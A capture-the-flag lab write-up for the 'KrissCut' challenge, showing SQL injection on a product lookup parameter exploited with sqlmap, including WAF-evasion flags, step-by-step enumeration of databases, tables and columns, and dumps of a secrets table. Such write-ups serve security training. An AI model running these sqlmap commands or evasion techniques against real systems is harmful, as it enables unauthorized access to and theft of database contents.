# KrissCut

### Lab Link
[Dashboard — WebVerse Pro](https://dashboard.webverselabs-pro.com/events/krisscut)

---

### Skills & Knowledge
- SQL Injection (Blind / UNION-based)
- Automated Exploitation with `sqlmap`
- Database Enumeration
- HTTP Tamper Scripts / WAF Evasion

---

## Vulnerability Overview

### Vulnerability Type: SQL Injection via `id` Parameter leading to Full Database Disclosure

> *Target: Product lookup endpoint (`/product?id=`)*

---

### Initial Reconnaissance & Restrictions

The `/product` endpoint accepts an `id` parameter used to look up and display product details. The parameter appeared to be passed into a backend SQL query without proper sanitization, making it a candidate for SQL injection testing.

Rather than manually crafting payloads, `sqlmap` was used to automate detection and exploitation, with `--random-agent` to rotate the User-Agent header and `--tamper=randomcase` to randomize SQL keyword casing and reduce the chance of simple signature-based filtering blocking the requests.

---

### Exploitation

- #### Step 1 — Enumerate Databases
    ```
    sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --dbs --technique=U --tamper=randomcase
    ```
    **Result:**
    ```
    available databases [2]:
    [*] information_schema
    [*] krisscut
    ```

- #### Step 2 — Enumerate Tables
    ```
    sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut --tables
    ```
    **Result:**
    ```
    Database: krisscut
    [4 columns]
    +----------+
    | products |
    | secrets  |
    +----------+
    ```

- #### Step 3 — Enumerate Columns
    ```
    sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut -T secrets,products --columns
    ```
    **Result:**
    ```
    Database: krisscut
    Table: secrets
    [4 columns]
    +--------+-------------+
    | Column | Type        |
    +--------+-------------+
    | value  | text        |
    | id     | int(11)     |
    | label  | varchar(96) |
    | note   | text        |
    +--------+-------------+

    Database: krisscut
    Table: products
    [7 columns]
    +-------------+--------------+
    | Column      | Type         |
    +-------------+--------------+
    | description | text         |
    | name        | varchar(120) |
    | category    | varchar(32)  |
    | id          | int(11)      |
    | image       | varchar(64)  |
    | in_stock    | int(11)      |
    | price_cents | int(11)      |
    +-------------+--------------+
    ```

- #### Step 4 — Dump Sensitive Column
    ```
    sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut -T secrets -C value --dump
    ```
    **Result:**
    ```
    Database: krisscut
    Table: secrets
    [3 entries]
    +--------------------------------------------+
    | value                                      |
    +--------------------------------------------+
    | cleanfade-2009                             |
    | sq0atp-PLACEHOLDER_POS_TOKEN                |
    | WEBVERSE{...unique...flag...} |
    +--------------------------------------------+
    ```

> *Note: Technique 2 below accomplishes the same result in a single command by dumping the entire database at once instead of enumerating tables/columns individually.*

---

## Proof of Concept

### Steps to Reproduce

1. Identify the vulnerable parameter: `id` on the `/product` endpoint.
2. Confirm injectability and enumerate available databases:
   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --dbs --technique=U --tamper=randomcase
   ```
3. Select the target database (`krisscut`) and enumerate its tables:
   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut --tables
   ```
4. Enumerate the columns of the `products` and `secrets` tables:
   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut -T secrets,products --columns
   ```
5. Dump the `value` column from the `secrets` table to extract sensitive data, including the flag:
   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut -T secrets -C value --dump
   ```
6. **Alternative (faster) approach** — dump the entire `krisscut` database in one command:
   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/product?id=8*" --batch --random-agent --technique=U --tamper=randomcase -D krisscut --dump
   ```
7. Confirm successful extraction by locating the flag string (`WEBVERSE{...}`) in the `secrets` table output.